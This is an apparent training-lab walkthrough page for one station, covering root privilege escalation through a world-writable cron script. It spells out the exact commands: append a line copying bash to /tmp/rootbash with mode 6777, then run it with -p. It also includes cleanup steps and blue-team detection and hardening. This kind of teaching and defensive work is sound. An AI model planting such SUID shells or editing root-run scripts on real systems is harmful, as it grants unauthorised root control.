# C02 · Station A — Writable Cron Script · ★☆☆☆

> **Chapter:** [[Chapter-02-Overview]] · **Next:** [[C02-Station-B-Writable-Sourced-Config]]
> **Host:** `hollow-backup-01` · **Target:** `/opt/maint/rotate.sh` (root cron, mode `0777`)
> **In one line:** The script root's cron runs every minute is world-writable. Append a line, wait up to 60 seconds, root executes your line.
>
> **This is the canonical page for the SUID-bash primitive** — the `cp /bin/bash … && chmod 6777 …` → `/tmp/rootbash -p` move that ends almost every cron and SUID station. Later pages cross-link back here instead of re-explaining it.

> **Jargon kit — skim this once:**
> - **cron** — a background service that wakes once a minute and runs any scheduled job whose time has come. Each job runs as a specified user (`root`, in all of Chapter 02).
> - **crontab line** — `m h dom mon dow user command`. Five time fields (minute, hour, day-of-month, month, day-of-week), a user, then a command. `*` in a time field means "every".
> - **UID / EUID / real UID** — *UID* and *real UID* are the same thing: who logged in (`1001` for labuser1). *EUID* ("effective UID") is the one the kernel checks for permissions. Setuid files raise EUID at exec time.
> - **SUID bit (setuid)** — octal `4000`. On an executable, it means *"when you run me, set the process's EUID to my owner's UID."* Root-owned + SUID = anyone who runs it gets `euid=0`.
> - **setgid bit** — octal `2000`. Same idea for group: EGID becomes the file's group GID. `chmod 6777` sets both SUID and setgid (4+2=6) along with `rwx` for everyone.
> - **sticky bit** — octal `1000`. On a directory, it means *"only the file's owner (or root) may delete or rename files here, regardless of the directory's write permission."* That's the `t` in `drwxrwxrwt` on `/tmp`.
> - **`cp SRC DEST`** — if DEST doesn't exist, cp creates it as a file with SRC's contents. If DEST is an existing file, cp overwrites it. If DEST is an existing directory, cp copies SRC *into* it (result: `DEST/<basename of SRC>`). That distinction matters for pitfall 6b.

New to this format? Read [[How-A-Chapter-Works]] first. For the wider idea of "root's code on a timer," see [[Cron-Privesc-Reference]].

---

## 1. Mission brief

Hollow's nightly backup box tidies logs under a scheduled `rotate.sh` — a script successive admins kept "fixing" with a `chmod` and never reverted. One of those fixes left the script world-writable, and root still runs it every minute. Append, wait, collect root.

---

## 2. Recon

You land as `labuser1`. Everything from here runs in that shell unless noted. The only question that matters on a cron box is **what runs on a schedule, and as whom?**

```bash
labuser1@target-cron:~$ cat /etc/cron.d/rtr-rotate
* * * * * root /opt/maint/rotate.sh
```

Decode the line field by field:

| Field | Value | Meaning |
|-------|-------|---------|
| minute | `*` | every minute |
| hour | `*` | every hour |
| day of month | `*` | every day |
| month | `*` | every month |
| day of week | `*` | every weekday |
| **user** | `root` | **the job runs as root** |
| command | `/opt/maint/rotate.sh` | the script cron executes |

The schedule file itself is root-owned and `0644` — you can't change it. But cron is only half the story; **what** it runs is the other half. Point your eyes at the file in the command field.

```bash
labuser1@target-cron:~$ ls -la /opt/maint/rotate.sh
-rwxrwxrwx 1 root root 115 ... /opt/maint/rotate.sh
```

Nine `rwx` characters in groups of three: owner, group, **other**. All three are `rwx`. That is mode `0777` — anybody on the box, labuser1 included, can write to it. Root still owns it, and cron still runs it as root.

Peek at the contents so you know what you're appending to:

```bash
labuser1@target-cron:~$ cat /opt/maint/rotate.sh
#!/bin/bash
# log tidy -- runs as root via cron
/usr/bin/find /var/log -type f -name "*.old" -delete 2>/dev/null

labuser1@target-cron:~$ id
uid=1001(labuser1) gid=1001(labuser1) groups=1001(labuser1)
```

You, UID 1001, can append to a file that UID 0 will execute in under 60 seconds. That is the whole bug.

---

## 3. The flaw

**A script that root executes on a timer is world-writable (`0777`) — so any user can rewrite root's next action.**

---

## 4. The exploit — see it first

### The flow

```mermaid
flowchart LR
    A["<b>labuser1</b> appends one line to<br/>/opt/maint/rotate.sh"] --> B["<b>cron tick</b> (every minute)<br/>bash runs rotate.sh <b>as root</b>"]
    B --> C{"bash executes every line,<br/>including your appended<br/><b>cp</b> and <b>chmod</b>"}
    C -->|"as root"| D["<b>cp /bin/bash /tmp/rootbash</b><br/>→ /tmp/rootbash created,<br/>owner <b>root:root</b>"]
    C -->|"as root"| E["<b>chmod 6777 /tmp/rootbash</b><br/>→ -rwsrwsrwx<br/>setuid+setgid+rwx for all"]
    E --> F["<b>labuser1</b> runs<br/>/tmp/rootbash <b>-p</b>"]
    F -->|"kernel: file is SUID+root-owned<br/>→ raise EUID to 0<br/>bash -p: keep it"| G["<b>root shell</b><br/>(euid=0)"]
    style C fill:#f39c12,stroke:#f1c40f,stroke-width:3px,color:#ffffff
    style D fill:#c0392b,stroke:#e74c3c,stroke-width:3px,color:#ffffff
    style G fill:#27ae60,stroke:#2ecc71,stroke-width:3px,color:#ffffff
```

### The surprise, side-by-side

```bash
# BEFORE — the script the admin wrote
labuser1@target-cron:~$ cat /opt/maint/rotate.sh
#!/bin/bash
# log tidy -- runs as root via cron
/usr/bin/find /var/log -type f -name "*.old" -delete 2>/dev/null

labuser1@target-cron:~$ ls -la /tmp/rootbash
ls: cannot access '/tmp/rootbash': No such file or directory


# AFTER — one appended line + one cron tick
labuser1@target-cron:~$ cat /opt/maint/rotate.sh
#!/bin/bash
# log tidy -- runs as root via cron
/usr/bin/find /var/log -type f -name "*.old" -delete 2>/dev/null
cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash

labuser1@target-cron:~$ ls -la /tmp/rootbash
-rwsrwsrwx 1 root root 1446024 ... /tmp/rootbash
```

**One-line mechanic:** root's cron runs the file *you* just rewrote, so your two appended commands (copy bash, set the SUID bit) run as root. The resulting `/tmp/rootbash` is a root-owned SUID copy of bash — a trapdoor to root for any user who runs it.

### Full commands

```bash
# 1. Plant the payload (one shell redirect, nothing more)
echo 'cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash' >> /opt/maint/rotate.sh

# 2. Wait for the next minute boundary
sleep 65

# 3. Verify the plant landed
ls -la /tmp/rootbash
# -rwsrwsrwx 1 root root 1446024 ... /tmp/rootbash   ← owner root, setuid+setgid

# 4. Collect root
/tmp/rootbash -p
# rootbash-5.2# id
# uid=1001(labuser1) gid=1001(labuser1) euid=0(root) egid=0(root) groups=0(root),1001(labuser1)
# rootbash-5.2# cat /root/flag.txt
# R2R{cr0n_runs_what_you_can_wr1te_m1nd_the_perms}
```

Why each piece:

| Token | Purpose |
|---|---|
| `echo '…'` | print the quoted string. Single quotes stop the shell from interpreting `$`, `&`, etc. |
| `cp /bin/bash /tmp/rootbash` | copy the real bash into `/tmp`. Because cron runs this as root, the copy is **owned by root**. |
| `&&` | run the next command **only if** the previous one succeeded. |
| `chmod 6777 /tmp/rootbash` | set the mode of the copy to `6777` — see [§4a](#4a-chmod-6777-digit-by-digit) for the digit breakdown. |
| `>>` | **append** redirect. A single `>` would clobber the script — the exploit would still work, but you'd lose the admin's original logic and tip off anyone who reads the file. |
| `/opt/maint/rotate.sh` | the file root will execute at the next tick. |
| `sleep 65` | wait one minute boundary. Cron ticks on the *wall clock* minute; 65 s guarantees you cross one. |
| `/tmp/rootbash -p` | run the SUID copy. `-p` keeps the inherited `euid=0` — see [§4c](#4c-why-the-p-flag-is-non-negotiable). |

### 4a. `chmod 6777` digit by digit

`chmod` mode `6777` is four octal digits. Each digit is three bits:

| Digit | Bit(s) | What it does |
|-------|--------|--------------|
| `6` | setuid (`4`) + setgid (`2`) | On exec, the process's **EUID** becomes the file's **owner UID**; EGID becomes the file's **group GID**. |
| `7` | rwx for **owner** | Owner can read, write, execute. |
| `7` | rwx for **group** | Group members same. |
| `7` | rwx for **other** | Everyone else same — including `labuser1`. |

That last `7` is why *you* can execute the copy afterwards; the leading `6` is why doing so promotes you to root. The one-sentence version: **the SUID bit on a root-owned executable means "run this as root."**

### 4b. Why copy bash into `/tmp` instead of touching `/bin/bash`

You could `chmod 6777 /bin/bash` and skip the copy, but you'd be modifying the shared system bash that every user and service relies on — noisy, and it breaks the box. Copy once, own the copy, leave originals alone. `/tmp` is the destination because it's writable by every user and the name doesn't collide with anything important.

### 4c. Why the `-p` flag is non-negotiable

Here is the detail that trips up roughly half of first-time exploiters.

When you `exec` a setuid-root program, the kernel sets your process's **EUID** to 0. Bash, on startup, notices the mismatch — your **real UID** is still 1001 (labuser1), your EUID is 0 (root) — and treats that as suspicious. In its default privileged-shell mitigation, bash **drops EUID back down to real UID**. You get a shell, but you get a shell as labuser1 again.

`-p` (privileged mode) disables that mitigation. Bash keeps the inherited `euid=0` and starts the interactive shell with it. Without `-p`:

```text
labuser1@target-cron:~$ /tmp/rootbash
rootbash-5.2$ id
uid=1001(labuser1) gid=1001(labuser1) groups=1001(labuser1)
```

With `-p`:

```text
labuser1@target-cron:~$ /tmp/rootbash -p
rootbash-5.2# id
uid=1001(labuser1) gid=1001(labuser1) euid=0(root) egid=0(root) groups=0(root),1001(labuser1)
```

### 4d. Reading `id`: UID vs EUID

Two different numbers, both real:

| Column | Meaning |
|--------|---------|
| `uid` (real UID) | Who logged in. The parent process launched the shell as this user. |
| `euid` (effective UID) | **The one the kernel checks for permissions.** When `euid=0`, every `open`/`read`/`exec` system call is checked as root. |

`euid=0` is root for every practical purpose that matters inside the shell. `cat /root/flag.txt` works because the kernel evaluates the read against EUID, and EUID is 0.

### 4e. Why the file must be owned by root

One more sanity point. `chmod 6777` on a file owned by `labuser1` would do nothing useful: the SUID bit would raise EUID to 1001, which is who you already are. The trick works only because **root's cron** is the one that runs `cp /bin/bash /tmp/rootbash` — so the destination is created with root as owner. SUID then promotes anyone who executes it to the file's owner. **SUID promotes to the owner, not to a fixed "root" value** — the owner just happens to be root here because root's cron created the file.

---

## 5. Why it works

**One-line mechanic:** cron trusts the schedule, root trusts the script's contents, and the kernel trusts the SUID bit — three trust chains stacked, and you poked a hole in the middle one.

1. **cron trusts the file.** `/etc/cron.d/rtr-rotate` tells cron to run `/opt/maint/rotate.sh` as root every minute. cron does not check the script's permissions or re-verify its contents between ticks — only that the schedule file itself is sanely owned (root, 0644).
2. **Root trusts the content.** `/opt/maint/rotate.sh` was once a tidy `find` one-liner. An admin's `chmod 777` left the content wide open, and nothing on the box checks what's inside the script before each tick.
3. **The kernel trusts SUID.** Once root's cron builds a root-owned, SUID copy of bash, the kernel's job is done: any user who `exec`s `/tmp/rootbash -p` gets `euid=0`.

You, `labuser1`, only ever *write* to a file. You never run anything as root directly. Root does the privileged work for you.

### Timeline

| T | Who | What |
|:-:|---|---|
| 0 | labuser1 | `echo '…' >> /opt/maint/rotate.sh` |
| 0–60s | cron (as root) | sleeps until the next minute boundary |
| ~60s | cron (as root) | `fork()` → `exec("/bin/bash", "/opt/maint/rotate.sh")` |
| ~60s | root/bash | runs every line in the script, including yours |
| ~60s | root/bash | `cp /bin/bash /tmp/rootbash` → `/tmp/rootbash` exists, owner root |
| ~60s | root/bash | `chmod 6777 /tmp/rootbash` → setuid + setgid + rwxrwxrwx |
| ~61s | labuser1 | `/tmp/rootbash -p` → EUID 0, kept by `-p` |
| ~61s | labuser1 | `cat /root/flag.txt` → `R2R{…}` |

---

## 6. Pitfalls

Six snags that catch almost everyone exactly once.

### 6a. The sticky bit on `/tmp` blocks `rm /tmp/rootbash`

```bash
labuser1@target-cron:~$ ls -ld /tmp
drwxrwxrwt 1 root root 4096 ... /tmp
```

The trailing **`t`** is the sticky bit. On a directory, it means *only the file's owner (or root) may unlink or rename files inside, regardless of the directory's write permission.* That's why `/tmp` can be world-writable without one user deleting another user's files.

After the cron fires, `/tmp/rootbash` is owned by root. `rm` as labuser1 fails:

```text
labuser1@target-cron:~$ rm /tmp/rootbash
rm: cannot remove '/tmp/rootbash': Operation not permitted
```

The fix: run the removal from inside your rootbash, where EUID is 0:

```bash
/tmp/rootbash -p -c 'rm -f /tmp/rootbash'
```

### 6b. Pre-creating `/tmp/rootbash` turns it into a directory

Some early readers "prepare the path" first:

```bash
mkdir /tmp/rootbash           # DO NOT do this
echo '…' >> /opt/maint/rotate.sh
```

Recall the `cp SRC DEST` rules from the jargon kit: when DEST is an **existing directory**, `cp` copies SRC *into* it. So on the next tick, root's cron creates `/tmp/rootbash/bash` — not `/tmp/rootbash`. Then `chmod 6777 /tmp/rootbash` sets SUID on the **directory**, which is meaningless for execution. Let `cp` create the file itself. Don't pre-create the destination.

### 6c. `cp SRC DEST` has three behaviours — know them

| Situation of DEST | What `cp SRC DEST` does |
|-------------------|-------------------------|
| DEST does not exist | **Create** DEST as a file with SRC's contents. |
| DEST is an existing **file** | **Overwrite** DEST with SRC's contents (DEST keeps its path). |
| DEST is an existing **directory** | **Copy** SRC *into* DEST → result is `DEST/<basename of SRC>`. |

The payload wants the first case. Don't pre-create DEST.

### 6d. Stale `/tmp/rootbash` from a previous station

When you move to Stations B–E, `/tmp/rootbash` from this one may still be on disk. Usually harmless, but if your Station B run fails *silently* and you check `/tmp/rootbash`, you might see a current-looking SUID binary that's actually from Station A. Delete between stations and re-plant cleanly:

```bash
/tmp/rootbash -p -c 'rm -f /tmp/rootbash'
```

And **revert `/opt/maint/rotate.sh`** when you're done, or every subsequent cron tick keeps re-planting:

```bash
/tmp/rootbash -p -c 'sed -i "/rootbash/d" /opt/maint/rotate.sh'
```

### 6e. Bash drops privileges without `-p`

Covered in §4c; worth repeating. `/tmp/rootbash` alone (no flag) hands you a labuser1 shell and makes you wonder why the exploit "didn't work." It worked — you just asked for the shell wrong. Always `-p`.

### 6f. `LD_PRELOAD` won't save a broken SUID plan

A common red herring: "If `-p` won't behave, I'll `LD_PRELOAD` a library into rootbash." You can't. The dynamic linker **drops `LD_PRELOAD` and `LD_LIBRARY_PATH` for SUID binaries** on purpose. If `-p` isn't giving you `euid=0`, check you really did `chmod 6777` and the file really is root-owned — don't reach for environment tricks.

---

## 7. Blue team: detect

**Find world-writable files anywhere on the box:**

```bash
find / -xdev -type f -perm -0002 ! -path '/proc/*' 2>/dev/null
```

| Token | What it does |
|-------|--------------|
| `find /` | walk from filesystem root |
| `-xdev` | don't cross mount points (keeps you off NFS, procfs) |
| `-type f` | regular files only |
| `-perm -0002` | match files where **at least** the other-write bit is set. The leading `-` means "all of these bits present" — with a single bit, that's just "this bit set". |
| `! -path '/proc/*'` | skip `/proc`'s odd virtual modes |
| `2>/dev/null` | silence permission-denied noise |

**Cross-reference with scheduled jobs:**

```bash
grep -RhE '^[^#]*\s(/[^ ]+)' /etc/crontab /etc/cron.d 2>/dev/null \
  | awk '{for (i=1;i<=NF;i++) if ($i ~ /^\//) print $i}' \
  | sort -u \
  | xargs -r ls -la 2>/dev/null \
  | grep -E '^-.{7}w'
```

In English: pull every absolute path mentioned by `/etc/crontab` or `/etc/cron.d/*`, `ls -la` each, keep lines where the **other-write** bit (`w` in position 9 of the mode string) is set. Any match is a Station A waiting to happen.

**auditd rule** — writes to the script trip an audit event:

```text
-w /opt/maint/rotate.sh -p wa -k rtr_cron_script
```

`-p wa` watches **w**rites and **a**ttribute changes. `-k` tags matching records so you can filter with `ausearch -k rtr_cron_script`.

---

## 8. Blue team: fix

Two commands close this specific hole:

```bash
chown root:root /opt/maint/rotate.sh
chmod 0755 /opt/maint/rotate.sh
```

| Command | Why |
|---------|-----|
| `chown root:root` | owner and group both root. The directory `/opt/maint` should match (`chown root:root /opt/maint && chmod 0755 /opt/maint`). |
| `chmod 0755` | owner `rwx` (7), group `r-x` (5), other `r-x` (5). Everyone can read/run the script; only root can edit it. If only root ever needs to run it, go `0700`. |

Structural fixes that prevent the whole bug class on this host:

- **Store cron-run scripts under a root-only directory** (`/usr/local/sbin/`, `/opt/<app>/bin/`), mode `0755`, `root:root`. Service accounts never need to write scripts root executes.
- **Add a compliance check.** One nightly `find` that `find`s any file referenced by `/etc/crontab`, `/etc/cron.d/*`, or any `cron.*` directory and alerts on group- or other-writable modes catches regressions the same day they land.
- **Revert incident `chmod`s.** Every "I'll just 777 it to see if that was the problem" needs a ticket to revert within 24 hours, or it stays like that for years.

---

## 9. What you learned

- **A scheduled job is root's code on a timer.** The whole cron bug class reduces to: *what writable thing does this root job trust?* — the script (this station), a config it sources ([[C02-Station-B-Writable-Sourced-Config]]), a drop directory it sweeps ([[C02-Station-C-Writable-Drop-Dir]]), a dir on its PATH ([[C02-Station-D-Cron-PATH-Hijack]]), or the filenames its wildcard expands ([[C02-Station-E-Tar-Wildcard-Injection]]).
- **`chmod 6777` + `/tmp/rootbash -p` is the universal ending.** Nearly every station in Chapter 02 and most in [[Chapter-01-Overview]] closes with exactly this one-two. Memorise the four octal digits (`6` = setuid+setgid; `777` = rwx for everyone), and remember why `-p` is mandatory: bash drops EUID on startup unless you tell it not to.
- **UID vs EUID is the whole SUID story.** The kernel checks EUID for permissions; SUID raises EUID to the file's owner at exec; `-p` stops bash from undoing it. Deeper mechanics: [[SUID-Privesc-Reference]].
- **Permissions decay with time.** `chmod 777` is a maintenance band-aid that outlives the maintenance. Hunt for it on real engagements the same way you did here: `find … -perm -0002` crossed with anything privileged.
- **The sticky bit on `/tmp` is a defender's friend, not yours.** Plan cleanup with it in mind (run `rm` from inside your rootbash), not against it.

Next up: [[C02-Station-B-Writable-Sourced-Config]] — same ending (`rootbash -p`), but the writable thing is a *config file* that a locked-down root script `source`s. The script passed review; its inputs didn't.
